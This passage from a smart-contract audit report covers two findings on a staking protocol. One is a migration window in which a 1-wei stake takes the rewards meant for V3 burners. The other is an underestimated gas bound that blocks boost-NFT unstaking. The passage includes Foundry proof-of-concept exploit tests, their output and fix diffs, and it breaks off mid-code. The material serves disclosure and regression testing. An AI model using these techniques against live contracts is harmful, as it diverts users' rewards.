  stream, is exactly the lever this fix removes.

Verified on a patched copy with exactly this diff:

- All 4 PoC cases revert `NotAuthorized` at the griefer's first `notifyReward()`; each control still passes.
- An open funder can still top up a running admin stream (10,000 RWD into a 7-day campaign), and every funded token is
  paid out.
- No other test in the team's suite fails.
- `MoatV4` is 20,360 bytes and `MoatCoreDeployer` 23,079 bytes (limit 24,576).

The 4 cases above should be added to the team's suite as regression tests.

## Team Response

Fixed.

# [L-14] A V3 Migration Moat Opens With Deposits On While Burners Hold No Points Until They Claim, so Early Stakers Take the Burners' Rewards Streamed Before the Claims

## Severity

Low Risk

**Impact: Medium.** Rewards funded before the burners claim go to whoever staked first. In the PoC, a holder with
0.5% of the points receives 23,715 of a 100,000 stream (47 times its share), or one wei takes the 23,333 streamed
before the first claim. Principal is not affected.

**Likelihood: Low.** The project has to fund before its burners have claimed. The docs present this as safe: rewards
emitted while nobody holds points "are parked and can be restarted, not lost". No attacker is needed, because holders
moving over take the emission; one wei staked in the block after the deployment takes all of it.

## Description

A V3 migration deploys a new Moat with a Merkle root of every V3 burner's amount. Each burner then calls
`claimMigratedBurn()` once to receive their bTokens, at 10 points per token. Until a burner claims, their points do not
exist: `totalPoints` holds only what has been deposited or claimed.

Rewards follow the points held at each moment. While **nobody** holds points, the emission is parked (`_advance()` runs
the zero clock, and the amount is added to `undistributed`), and a rewards admin can restart it with
`renotifyUndistributed()`. In a migration, this parking is what would keep the emission before the claims for the
burners.

The migration procedure leaves a window in which the burners cannot hold points but anyone else can:

1. The Safe deploys the migration Moat with the calldata from the README's snapshot step
   (`BurnSnapshot.deployCalldata()`). That calldata leaves every deposit type open, and the factory applies it as
   sent.
2. The claim file is published to the front end only after the deployment (README step 5), so in practice no burner
   can claim before it is published. Claims then arrive over hours or days.
3. Anyone can stake in that window: holders moving over from V3 or from an existing V4 Moat (README: "its holders
   can move over"), or anyone watching `MoatDeployed`.
4. If the project starts its stream in that window, every second of it is paid to those early stakers, who hold all
   the points that exist. Their share by points, once the burners have claimed, is tiny. Because points exist,
   nothing is parked and there is nothing to restart.

Consequences, all measured in the PoC (4 burners with 10,000,000 points; 100,000 streamed over 30 days; burners claim
on day 7):

- **Honest holders moving over.** A V3 staker moves 50,000 over on day 0, which is 0.5% of the points once the
  burners have claimed. It receives 23,715. Started after the claims, the same stream pays it 498.
- **One wei.** A stake of 1 wei takes the whole 23,333 emitted before the first claim. Without it, those 23,333 are
  parked and restarted, and the burners receive all 100,000.
- **Instant drops (for reference).** `distributeReward()` pays the points held at that moment, as documented, so a
  drop sent before the first claim also goes to the early stake (20,000 of 20,000, test 5).
- **The project cannot close the window afterwards.** `setDeposits(false, false, false)` in its own transaction
  stops only new deposits. A stake that landed between the Safe's deployment and that transaction keeps earning.

The take is exactly the emission between the start of funding and the first claim: 833 for 6 hours, 3,333 for one
day, 10,000 for three days and 23,333 for seven. A stream started after the first claim gives the one-wei stake
nothing (test 6).

A project has good reason to fund at once. `docs/V3-TO-V4.md` tells it: "Rewards earned while nobody holds points
are parked and can be restarted, not lost"; and that in V4 "a stake placed just before funding earns only the seconds
it holds". A project that relies on the parking funds at deployment, and one wei turns "not lost" into "paid to a
stranger". A project that already runs a V4 Moat moves its reward program and its holders over together (README:
"its holders can move over"), which is case 1 with no attacker at all.

This is not the documented front-running case. `docs/AUDIT.md` lists only that "an instant `distributeReward()` can be
front-run by a stake just before it. Streams cannot." Here a stream is taken, and the stake need not come just
before anything. It only has to be in place before the burners can claim, and the migration procedure guarantees
that window. Nothing in the README's migration steps says when the project may start funding.

## Location of Affected Code

`claimMigratedBurn()`: a burner's points exist only from the claim:

File: [src/MoatV4Admin.sol#L290-L299](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L290-L299)

```solidity
function claimMigratedBurn(uint256 amount, bytes32[] calldata proof) external viaMoat nonReentrant {
    bytes32 root = _core().burnMigrationRoot();
    if (root == bytes32(0)) revert BadProof();
    if (migratedBurnClaimed[msg.sender]) revert AlreadyClaimed();
    bytes32 leaf = keccak256(bytes.concat(keccak256(abi.encode(msg.sender, amount))));
    if (!MerkleProof.verifyCalldata(proof, root, leaf)) revert BadProof();
    migratedBurnClaimed[msg.sender] = true;
    _bToken().mint(msg.sender, amount); // points added in onBalanceMove
    emit MigratedBurnClaimed(msg.sender, amount);
}
```

`_advance()`: emission parks only while nobody holds points; 1 wei of points ends it:

File: [src/MoatBase.sol#L334-L343](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L334-L343)

```solidity
function _advance(Clocks memory c, uint256 dt, uint256 pts, bool nftOn) internal pure {
    if (dt == 0) return;
    if (pts == 0) {
        c.zero += dt;
    } else {
        uint256 d = (dt * CLOCK) / pts;
        c.clock += d;
        if (nftOn) c.clockNft += d;
    }
}
```

`deployMoat()`: a migration Moat opens with deposits as requested (all open in the README's calldata):

File: [src/factory/MoatFactoryV4.sol#L148](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/factory/MoatFactoryV4.sol#L148)

```solidity
if (p.stakingOff || p.lockingOff || p.burningOff) a.setDeposits(!p.stakingOff, !p.lockingOff, !p.burningOff);
```

## Impact

- **The burners' rewards go to early stakers.** Every unit streamed before the burners claim is paid to whoever
  staked first. The burners lose it for good: 23,217 of 100,000 in the PoC when honest holders move over, and
  23,333 when one wei is staked.
- **No attacker is needed.** Holders following the README's "its holders can move over" receive 47 times their
  share by points (23,715 instead of 498).
- **One wei defeats the protocol's own parking.** Without it, the same 23,333 is parked, restarted, and paid to the
  burners in full.
- **The project cannot undo it.** Closing deposits after the deployment leaves an earlier stake earning.
- **It repeats on every migration.** Each migration Moat is deployed in a public Safe transaction.
- Principal is not affected; the loss is the rewards the project funds for its V3 community.

## Proof of Concept

Complete PoC file: `test/findings/L14_MigrationClaimWindow.t.sol`. It runs on the production route: the protocol is
deployed with `ProtocolDeploy`, the burn list is built with `BurnMerkle`, and the Safe deploys the migration Moat with
the calldata the README's snapshot step produces (`BurnSnapshot.deployCalldata()`). Each case is compared with a
control.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {MoatV4Admin} from "../../src/MoatV4Admin.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {BurnMerkle} from "../../script/BurnMerkle.sol";
import {BurnSnapshot} from "../../script/BurnSnapshot.s.sol";
import {MockERC20} from "../utils/Mocks.sol";

/// [L-14] A migration Moat counts V3 burners' points only from their `claimMigratedBurn`, and it opens with deposits
/// on. Whatever a stream pays before the burners claim goes to whoever staked first: holders moving over from V3, or
/// one wei placed by anyone, which also switches off the parking that would otherwise keep that emission.
///
/// Production route: ProtocolDeploy + the Safe's `deployMoat` built exactly as the README's migration procedure builds it
/// (`BurnSnapshot.deployCalldata`). 4 V3 burners of 250,000 each (10,000,000 points); the project streams 100,000 over
/// 30 days.
contract L14_MigrationClaimWindowTest is Test {
    uint256 constant T0 = 1_000 days;
    uint256 constant BURN_EACH = 250_000e18;
    uint256 constant FUND = 100_000e18;
    uint256 constant MOVED = 50_000e18;
    uint256 constant TOL = 1e18;

    ProtocolDeploy.Protocol p;
    BurnSnapshot snap;
    MockERC20 token;
    MockERC20 reward;
    MoatV4 m;
    address safe = makeAddr("safe");
    address project = makeAddr("projectWallet");
    address mover = makeAddr("v3Staker"); // a V3 staker moving over, no burns
    address sniper = makeAddr("sniper"); // no V3 history
    address[4] b;
    BurnMerkle.Claim[] claims;
    bytes32[][] proofs;
    uint256 salt; // a fresh root per deployment (a root works once per chain)

    function setUp() public {
        vm.warp(T0);
        p = ProtocolDeploy.deploy(safe, safe);
        snap = new BurnSnapshot();
        token = new MockERC20("Project", "PRJ", 18);
        reward = new MockERC20("Reward", "RWD", 18);
        b = [makeAddr("b1"), makeAddr("b2"), makeAddr("b3"), makeAddr("b4")];
        reward.mint(project, FUND * 10);
        token.mint(sniper, 1e18);
        token.mint(mover, MOVED);
    }

    /// The Safe deploys the migration Moat with the calldata the README's snapshot step produces.
    function _deploy() internal {
        BurnMerkle.Claim[] memory raw = new BurnMerkle.Claim[](4);
        for (uint256 i; i < 4; ++i) {
            raw[i] = BurnMerkle.Claim(b[i], BURN_EACH + salt);
        }
        salt++;
        BurnMerkle.Claim[] memory c = BurnMerkle.prepare(raw);
        bytes32[][] memory lv = BurnMerkle.build(c);
        delete claims;
        delete proofs;
        for (uint256 i; i < c.length; ++i) {
            claims.push(c[i]);
            proofs.push(BurnMerkle.proof(lv, i));
        }
        BurnSnapshot.Result memory r;
        r.stakingToken = address(token);
        r.root = BurnMerkle.root(lv);
        address[] memory rw = new address[](1);
        rw[0] = address(reward);
        bytes memory data = snap.deployCalldata(r, project, rw, 0);
        vm.prank(safe);
        (bool ok, bytes memory ret) = address(p.factory).call(data);
        require(ok, "Safe deploy");
        m = MoatV4(abi.decode(ret, (MoatFactoryV4.Deployment)).moat);
        vm.prank(project);
        reward.approve(address(m), type(uint256).max);
        vm.prank(sniper);
        token.approve(address(m), type(uint256).max);
        vm.prank(mover);
        token.approve(address(m), type(uint256).max);
    }

    function _fund() internal {
        vm.prank(project);
        m.notifyReward(address(reward), FUND, 30 days);
    }

    function _claimBurn(address who) internal {
        for (uint256 i; i < claims.length; ++i) {
            if (claims[i].account == who) {
                vm.prank(who);
                MoatV4Admin(address(m)).claimMigratedBurn(claims[i].amount, proofs[i]);
                return;
            }
        }
        revert("not listed");
    }

    function _claimAll() internal {
        for (uint256 i; i < 4; ++i) {
            _claimBurn(b[i]);
        }
    }

    function _rewardsOf(address u) internal returns (uint256 got) {
        address[] memory t = new address[](1);
        t[0] = address(reward);
        uint256 before = reward.balanceOf(u);
        vm.prank(u);
        m.claim(t, new uint256[](0));
        got = reward.balanceOf(u) - before;
    }

    function _burnersTotal() internal returns (uint256 s) {
        for (uint256 i; i < 4; ++i) {
            s += _rewardsOf(b[i]);
        }
    }

    function _parked() internal view returns (uint256 u) {
        (,,,,,,, u) = MoatV4Admin(address(m)).rewards(address(reward));
    }

    /// The whole stream's emission over `secs` seconds.
    function _emitted(uint256 secs) internal pure returns (uint256) {
        return (FUND * secs) / 30 days;
    }

    /// 1. No attacker. A V3 staker moves 50,000 over on day 0 (0.5% of the points once the burners claim); the burners
    ///    claim on day 7. Funded at deployment, the mover receives 23,715. Control: funded after the claims, the same
    ///    mover receives 498, its share by points.
    function test_1_HoldersMovingOverTakeTheBurnersPreClaimEmission() public {
        uint256 s0 = vm.snapshotState();

        // Control: the stream starts after the burners have claimed.
        _deploy();
        vm.prank(mover);
        m.stake(MOVED);
        vm.warp(T0 + 7 days);
        _claimAll();
        _fund();
        vm.warp(T0 + 38 days);
        uint256 moverControl = _rewardsOf(mover);
        uint256 burnersControl = _burnersTotal();
        vm.revertToState(s0);

        // Funded at deployment, as soon as the Moat exists.
        _deploy();
        _fund();
        vm.prank(mover);
        m.stake(MOVED);
        vm.warp(T0 + 7 days);
        _claimAll();
        vm.warp(T0 + 31 days);
        uint256 moverGot = _rewardsOf(mover);
        uint256 burnersGot = _burnersTotal();

        emit log_named_decimal_uint("control (funded after the claims): mover receives", moverControl, 18);
        emit log_named_decimal_uint("control: burners receive", burnersControl, 18);
        emit log_named_decimal_uint("funded at deployment: mover receives", moverGot, 18);
        emit log_named_decimal_uint("funded at deployment: burners receive", burnersGot, 18);
        uint256 fairShare = (FUND * MOVED) / (MOVED + 4 * BURN_EACH * 10);
        assertApproxEqAbs(moverControl, fairShare, TOL, "control: the mover earns its share by points (~498)");
        assertApproxEqAbs(moverGot, _emitted(7 days) + (_emitted(23 days) * MOVED) / (MOVED + 4 * BURN_EACH * 10), TOL,
            "the mover takes all 7 pre-claim days, then its share");
        assertGt(moverGot, 45 * moverControl, "over 45x its share by points");
        assertApproxEqAbs(burnersControl - burnersGot, moverGot - moverControl, TOL, "the burners lose what it gains");
    }

    /// 2. One wei. Control: with nobody staked, the 7 pre-claim days are parked, the project restarts them, and the
    ///    burners receive the whole 100,000. With 1 wei staked, nothing is parked and the sniper takes those 7 days.
    function test_2_OneWeiTakesThePreClaimEmissionAndStopsTheParking() public {
        uint256 s0 = vm.snapshotState();
        (uint256 burnersControl,, uint256 parkedControl) = _runWithParking(false);
        vm.revertToState(s0);
        (uint256 burnersAttacked, uint256 sniperGot, uint256 parkedAttacked) = _runWithParking(true);
        emit log_named_decimal_uint("control: parked before the claims", parkedControl, 18);
        emit log_named_decimal_uint("control: burners receive", burnersControl, 18);
        emit log_named_decimal_uint("1 wei staked: burners receive", burnersAttacked, 18);
        emit log_named_decimal_uint("1 wei staked: sniper receives", sniperGot, 18);
        assertApproxEqAbs(parkedControl, _emitted(7 days), TOL, "control: the first 7 days are parked");
        assertApproxEqAbs(burnersControl, FUND, TOL, "control: the burners receive the whole 100,000");
        assertEq(parkedAttacked, 0, "1 wei of points: nothing is parked");
        assertApproxEqAbs(sniperGot, _emitted(7 days), TOL, "the sniper takes the 7 days");
        assertApproxEqAbs(burnersControl - burnersAttacked, sniperGot, TOL, "sniper gain == burners' loss");
    }

    /// Funded at deployment, burners claim on day 7; the project restarts whatever was parked.
    function _runWithParking(bool withSniper) internal returns (uint256 burners, uint256 sniperGot, uint256 parked) {
        _deploy();
        _fund();
        if (withSniper) {
            vm.prank(sniper);
            m.stake(1); // 1 wei, the block after the Safe's deployment
        }
        vm.warp(T0 + 7 days);
        parked = _parked();
        _claimAll();
        if (parked > 0) {
            vm.prank(project);
            m.renotifyUndistributed(address(reward), 23 days); // fold the parked part into the running stream
        }
        vm.warp(T0 + 45 days);
        burners = _burnersTotal();
        if (withSniper) sniperGot = _rewardsOf(sniper);
    }

    /// 3. The take is the whole emission from funding to the first claim: 6 hours, 1, 3 and 7 days.
    function test_3_TakeEqualsTheEmissionBeforeTheFirstClaim() public {
        uint256[4] memory gap = [uint256(6 hours), 1 days, 3 days, 7 days];
        for (uint256 k; k < 4; ++k) {
            uint256 s0 = vm.snapshotState();
            _deploy();
            _fund();
            vm.prank(sniper);
            m.stake(1);
            vm.warp(T0 + gap[k]);
            _claimAll();
            vm.warp(T0 + 31 days);
            uint256 got = _rewardsOf(sniper);
            emit log_named_decimal_uint("sniper take for this gap", got, 18);
            assertApproxEqAbs(got, _emitted(gap[k]), TOL, "the whole emission before the first claim");
            vm.revertToState(s0);
        }
    }

    /// 4. The project cannot close the window afterwards: switching deposits off in its own transaction, after the Safe's
    ///    deployment, does not remove a stake that landed in between.
    function test_4_SwitchingDepositsOffAfterTheDeploymentIsTooLate() public {
        _deploy();
        vm.prank(sniper);
        m.stake(1);
        vm.prank(project);
        MoatV4Admin(address(m)).setDeposits(false, false, false);
        _fund();
        vm.warp(T0 + 7 days);
        _claimAll();
        vm.warp(T0 + 31 days);
        assertApproxEqAbs(_rewardsOf(sniper), _emitted(7 days), TOL, "the stake already in keeps the window");
    }

    /// 5. An instant drop. The 1-wei stake is placed at deployment, not "just before" anything; a 20,000 welcome drop
    ///    sent any time before the first claim goes to it in full. Control: with nobody staked, the whole drop is
    ///    parked, the project restarts it after the claims, and the burners receive it.
    function test_5_OneWeiTakesAWholeDropSentAnyTimeBeforeTheClaims() public {
        uint256 drop = 20_000e18;
        uint256 s0 = vm.snapshotState();

        _deploy();
        vm.warp(T0 + 2 days);
        vm.prank(project);
        m.distributeReward(address(reward), drop);
        assertEq(_parked(), drop, "control: the whole drop is parked");
        vm.warp(T0 + 3 days);
        _claimAll();
        vm.prank(project);
        m.renotifyUndistributed(address(reward), 7 days);
        vm.warp(T0 + 11 days);
        uint256 burnersControl = _burnersTotal();
        vm.revertToState(s0);

        _deploy();
        vm.prank(sniper);
        m.stake(1); // in the block after the deployment, two days before the drop
        vm.warp(T0 + 2 days);
        vm.prank(project);
        m.distributeReward(address(reward), drop);
        vm.warp(T0 + 3 days);
        _claimAll();
        vm.warp(T0 + 11 days);
        uint256 sniperGot = _rewardsOf(sniper);
        uint256 burnersGot = _burnersTotal();
        emit log_named_decimal_uint("control: burners receive of the drop", burnersControl, 18);
        emit log_named_decimal_uint("1 wei staked: sniper receives of the drop", sniperGot, 18);
        assertApproxEqAbs(burnersControl, drop, TOL, "control: the burners receive the whole drop");
        assertApproxEqAbs(sniperGot, drop, TOL, "the sniper receives the whole drop");
        assertEq(burnersGot, 0, "the burners receive nothing of it");
    }

    /// 6. Control for the precondition: when the stream starts after the first claim, the 1-wei stake earns nothing.
    function test_6_Control_FundingAfterTheFirstClaim() public {
        _deploy();
        vm.prank(sniper);
        m.stake(1);
        vm.warp(T0 + 1 hours);
        _claimBurn(b[0]);
        _fund();
        vm.warp(T0 + 3 days);
        _claimBurn(b[1]);
        _claimBurn(b[2]);
        _claimBurn(b[3]);
        vm.warp(T0 + 34 days);
        assertLt(_rewardsOf(sniper), 1e6, "1 wei earns nothing once a burner holds points");
    }
}
```

Run:

```sh
forge test --match-path test/findings/L14_MigrationClaimWindow.t.sol -vv
```

Result (6/6 pass on both the `shanghai` and `paris` builds):

```
[PASS] test_1_HoldersMovingOverTakeTheBurnersPreClaimEmission()
  control (funded after the claims): mover receives: 497.512437810945273631
  control: burners receive: 99502.487562189054726368
  funded at deployment: mover receives: 23714.759535655058043117
  funded at deployment: burners receive: 76285.240464344941956880
[PASS] test_2_OneWeiTakesThePreClaimEmissionAndStopsTheParking()
  control: parked before the claims: 23333.333333333333333333
  control: burners receive: 99999.999999999999999996
  1 wei staked: burners receive: 76666.666666666666666664
  1 wei staked: sniper receives: 23333.333333333333333333
[PASS] test_3_TakeEqualsTheEmissionBeforeTheFirstClaim()
  sniper take for this gap: 833.333333333333333333
  sniper take for this gap: 3333.333333333333333333
  sniper take for this gap: 10000.000000000000000000
  sniper take for this gap: 23333.333333333333333333
[PASS] test_4_SwitchingDepositsOffAfterTheDeploymentIsTooLate()
[PASS] test_5_OneWeiTakesAWholeDropSentAnyTimeBeforeTheClaims()
  control: burners receive of the drop: 19999.999999999999999996
  1 wei staked: sniper receives of the drop: 20000.000000000000000000
[PASS] test_6_Control_FundingAfterTheFirstClaim()
Suite result: ok. 6 passed; 0 failed; 0 skipped
```

| Test                                                        | Setup                                                                                                    | Result                                                                                                                                 |
| ----------------------------------------------------------- | -------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------- |
| `test_1_HoldersMovingOverTakeTheBurnersPreClaimEmission()`  | a V3 staker moves 50,000 over on day 0; burners claim on day 7; funded at deployment vs after the claims | control: the mover receives 498 (its share by points). Funded at deployment: 23,715 (47x); the burners lose 23,217                     |
| `test_2_OneWeiTakesThePreClaimEmissionAndStopsTheParking()` | funded at deployment; burners claim on day 7; the parked part restarted                                  | control: 23,333 parked, the burners receive 100,000. With 1 wei staked: nothing parked, the sniper receives 23,333, the burners 76,667 |
| `test_3_TakeEqualsTheEmissionBeforeTheFirstClaim()`         | 1 wei staked; first claims after 6 hours, 1, 3 and 7 days                                                | the sniper receives 833, 3,333, 10,000 and 23,333                                                                                      |
| `test_4_SwitchingDepositsOffAfterTheDeploymentIsTooLate()`  | the sniper stakes, then the project closes deposits and funds                                            | the sniper still receives the 7 days                                                                                                   |
| `test_5_OneWeiTakesAWholeDropSentAnyTimeBeforeTheClaims()`  | 1 wei staked at deployment; a 20,000 drop on day 2; claims on day 3                                      | control: the whole drop is parked, restarted, and the burners receive 20,000. With 1 wei: the sniper receives 20,000, the burners 0    |
| `test_6_Control_FundingAfterTheFirstClaim()`                | the stream starts after the first claim                                                                  | the 1-wei stake receives nothing                                                                                                       |

## Recommendation

At minimum, add one step to the README's migration procedure, after "Publish":

> **6. Fund, then open.** Start reward streams once the burners have claimed. If a stream started earlier, restart
> what was parked with `renotifyUndistributed()`. Then open deposits with `setDeposits(true, true, true)`.

For defence in depth, open every migration Moat with deposits closed, in the same transaction as its deployment, so no
outsider can hold points before the burners. While nobody holds points the protocol parks the emission, and the project
restarts it once the burners have claimed. The primary admin opens deposits after the claims.

```diff
 // src/factory/MoatFactoryV4.sol, deployMoat
-        if (p.stakingOff || p.lockingOff || p.burningOff) a.setDeposits(!p.stakingOff, !p.lockingOff, !p.burningOff);
+        // A migration Moat opens with deposits closed: V3 burners only hold points once they claim, so a deposit placed
+        // before the claims would take everything streamed until then. The primary admin opens them after the claims.
+        bool migration = p.burnMigrationRoot != bytes32(0);
+        bool sOff = p.stakingOff || migration;
+        bool lOff = p.lockingOff || migration;
+        bool bOff = p.burningOff || migration;
+        if (sOff || lOff || bOff) a.setDeposits(!sOff, !lOff, !bOff);
```

Why both parts:

- **The README step** is the minimum fix: a stream started after the claims leaves nothing for an early stake to
  take (test 6). It also tells the project when to open deposits and how to recover a stream started early.
- **The factory change** removes the outsider window whatever calldata the Safe sends: no outsider can hold points
  before the burners, so streams park until the burners claim. It does not order the burners among themselves: the
  first burner to claim still earns before later ones, as any holder does. It needs no new state, and
  `claimMigratedBurn()` already ignores the deposit switches, so burners can claim while deposits are closed. A
  project closing deposits itself after the deployment would be too late (test 4).

Notes:

- Behaviour change: a migration Moat refuses `stake()`, `lock()` and `burnForPoints()` until its primary admin opens them.
  Holders moving over wait for that. `unstake()`, exits, claims and `claimMigratedBurn()` are unaffected. Ordinary Moats
  do not change.
- The primary admin chooses when to open deposits. Until then, rewards are parked while no burner has claimed and are
  shared only by burners after that. A burner who claims later earns from their claim, like any holder.
- Gas: one extra `setDeposits()` call, inside the deployment of migration Moats only (+4,013 gas per deployment).

Verified on a patched copy with exactly this diff:

- All 6 PoC cases revert at their first deposit (`DepositsClosed`); `stake()`, `lock()` and `burnForPoints()` all revert
  before the claims.
- Funded at deployment, burners claiming on day 7: the 7 days park, the project restarts them and opens deposits,
  and the mover then stakes. The burners receive 99,502 and the mover 498, its share by points.
- Claims first, then funding, then deposits opened: each burner receives a quarter, and staking works afterwards.
- No test in the team's suite fails, including `test/BurnMigration.t.sol`.
- `MoatFactoryV4` stays at 5,924 bytes (`shanghai`) / 6,052 (`paris`).

The 6 PoC cases and the two recovery flows above should be added to the team's suite as regression tests.

## Team Response

Fixed.

# [L-15] The Documented ~5.0M Gas Bound for an NFT Boost Change Is Measured With Unfunded Reward Tokens: With Funded Tokens, a Holder's Boost-NFT Unstake Needs up to 26M Gas and Exceeds a 10M Helicon Block

## Severity

Low Risk

**Impact: Medium.** A holder with many attached locks cannot get their boost NFT back, or claim or emergency-withdraw
over all their locks, in one transaction on a 10M-gas Helicon chain. No funds are lost, and other holders, funders and
the Safe are not affected.

**Likelihood: Low.** It needs an account with many attached locks and at least 6 funded reward tokens added to the
Moat after those locks were attached. Adding reward tokens (up to 25) is a normal primary-admin action.

## Description

An NFT boost change re-applies an account's boost to every lock it has attached. `NftBoostModule.stake()` and `unstake()`
both make this call, so a holder cannot get a boost NFT back without it. For each attached lock it settles every
reward token, and settling an attached lock writes two debt slots per token (`_positionDebt`, `_positionNftDebt`).

The loop is bounded by the attach budget, `(attached locks + 1) × reward tokens ≤ ATTACH_BUDGET (200)`. That budget is
checked only when a lock is attached, and only against the number of reward tokens **at that moment**. A primary
admin can add tokens later, up to 25, so the loop can grow to 20 locks × 25 tokens. The R-22 fix (`docs/REVIEW.md`)
and the README accept this and give the cost as "~5.0M". That figure comes from `test_Gas_RemainingLockLoopsUnder8M()`
(`test/FinalReview.t.sol`), which adds 24 reward tokens but **never funds them**. An unfunded token's accumulators
stay 0, so every debt write stores 0 over 0 and costs almost nothing.

A funded token behaves differently. For a token added after a lock was attached, the lock's two debt slots are still
empty, and the first settlement after the token starts streaming writes both from 0 to non-zero: two fresh slots of
about 22.1k gas each. The boost change settles every attached lock at once, so the first one after `K` funded tokens
are added pays `attached locks × K × 2` fresh writes in one transaction. With 20 attached locks that is **3.73M +
1.07M per added funded token**: the call stops fitting a 10M block at 6 added tokens, and in the team's own test shape
(1 + 24 tokens) it costs **26.35M** once the added tokens are funded.

The README's suggested way out, detaching first, costs boost: after all 20 locks are detached, the budget (checked
against today's 25 tokens) admits only 8 of them again, and each detach costs up to 1.43M, not the "under 1M" stated.

## Location of Affected Code

`setNftBoost()`: settles every attached lock for every reward token:

File: [src/MoatV4.sol#L203-L209](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L203-L209)

```solidity
uint256[] storage ids = _attached[account];
uint256 len = ids.length;
for (uint256 i; i < len; ++i) {
    uint256 id = ids[i];
    _settlePositionFor(id, account);
    _setLockBoost(id, bps);
}
```

`_settlePositionFor()`: two debt writes per attached lock per token:

File: [src/MoatBase.sol#L689-L691](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L689-L691)

```solidity
_positionDebt[tok][id] = a.acc;
// NFT boost debts are tracked only while attached (the only time a lock has an NFT boost).
if (attached) _positionNftDebt[tok][id] = a.accNft;
```

`attachLock()`: the budget uses today's token count, not the maximum:

File: [src/MoatV4Admin.sol#L264-L265](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L264-L265)

```solidity
uint256 n = _rewardTokens.length;
if (len >= MAX_ATTACHED || (len + 1) * (n == 0 ? 1 : n) > ATTACH_BUDGET) revert TooManyAttached();
```

`NftBoostModule.unstake()`: the only way to get a boost NFT back runs the loop:

File: [src/NftBoostModule.sol#L101](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/NftBoostModule.sol#L101)

```solidity
moat.setNftBoost(msg.sender, total);
```

## Impact

Each party's next action, tried alone from the same state as one transaction capped at 10M gas. Control: 20 attached
locks, 10 funded tokens, none added later. Case: the same Moat after 15 funded tokens were added.

| Party / action                                           | Control  | Case                |
| -------------------------------------------------------- | -------- | ------------------- |
| Holder: `module.unstake()` (get the boost NFT back)      | ✅ 3.73M | ❌ needs **19.73M** |
| Holder: `claim(all tokens, all 20 locks)`                | ✅ 4.27M | ❌ needs **20.99M** |
| Holder (in emergency): `emergencyWithdraw(all 20 locks)` | ✅ 4.33M | ❌ needs **17.90M** |
| Holder: `earlyExitLock()` of one lock                    | ✅ 0.46M | ✅ 1.50M            |
| Holder: sToken `unstake()`                               | ✅ 0.47M | ✅ 1.74M            |
| Bystander: `claim()` over their own lock                 | ✅ 1.39M | ✅ 3.35M            |
| Funder: `notifyReward()`                                 | ✅ 0.22M | ✅ 0.22M            |
| Safe: `enterEmergency()`                                 | ✅ 1.61M | ✅ 3.93M            |

- **The holder's account-wide calls cannot be included in a 10M block,** including the only call that returns their
  boost NFT.
- **The documented limit is wrong by up to 5x,** so operators and front ends treat these calls as safe on Helicon
  chains when they are not.
- **The suggested recovery loses boost.** Detaching leaves only 8 of 20 locks re-attachable.

The holder's funds are not lost: settling the locks with `claim([], ids)` in batches of 5 (at most 6.16M each), then
unstaking (5.38M), pays exactly the same rewards as one oversized call, but nothing documents this route.

## Proof of Concept

Complete PoC file: `test/findings/L15_BoostChangeGasBoundUnfundedTokens.t.sol`, on the production route
(`ProtocolDeploy` + `MoatFactoryV4.deployMoat()`). `_world(initial, added, funded)` deploys a Moat with `initial` funded
tokens, attaches 20 locks for the holder, stakes a +20% boost NFT, then adds `added` tokens. A bystander stakes first,
so every accumulator is non-zero, as on a live Moat. A failure at 10M must be out of gas only (no revert data) and
succeed from the same state with a larger cap.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {MoatV4Admin} from "../../src/MoatV4Admin.sol";
import {NftBoostModule} from "../../src/NftBoostModule.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {MockERC20, MockERC721} from "../utils/Mocks.sol";

/// [L-15] The documented bound for the one loop over an account's attached locks (an NFT boost change: "~5.0M gas at
/// 20 attached locks x 25 reward tokens", R-22 / README) is measured with reward tokens that are never funded.
/// With funded tokens added after the locks were attached, the first boost change writes two fresh debt slots per
/// attached lock per added token, so a holder's boost-NFT unstake (and a claim or emergency withdrawal over all their
/// locks) no longer fits a 10M Helicon block. Settling the locks in batches first is a no-loss way out.
/// Production route: ProtocolDeploy + factory.deployMoat. Each top-level call is its own transaction (isolate = true).
contract L15_BoostChangeGasBoundUnfundedTokensTest is Test {
    ProtocolDeploy.Protocol p;
    MockERC20 token;
    MockERC721 boostNft;

    address safe = makeAddr("platformSafe");
    address feeRecipient = makeAddr("feeRecipient");
    address admin = makeAddr("projectAdmin");
    address alice = makeAddr("alice"); // holder: 20 attached locks + a boost NFT
    address bob = makeAddr("bob"); // bystander: a stake and one lock

    uint256 constant BLOCK = 10_000_000; // Helicon default block (README Known limits)
    uint256 constant BIG = 100_000_000; // cap used only to measure a call that does not fit BLOCK
    uint256 constant LOCKS = 20; // MAX_ATTACHED

    struct World {
        MoatV4 m;
        NftBoostModule mod;
        address[] toks;
        uint256[] ids;
        uint256 bobId;
    }

    function setUp() public {
        vm.warp(1_000 days + 5 hours + 7); // off the day boundary
        p = ProtocolDeploy.deploy(safe, feeRecipient);
        token = new MockERC20("Project", "PRJ", 18);
        boostNft = new MockERC721();
    }

    /// `initial` funded reward tokens at deployment; alice attaches 20 locks and stakes a +20% boost NFT; then the
    /// project adds `added` reward tokens (funded or not). Accumulators are non-zero before any lock exists.
    function _world(uint256 initial, uint256 added, bool fundAdded) internal returns (World memory w) {
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(token);
        vm.prank(admin);
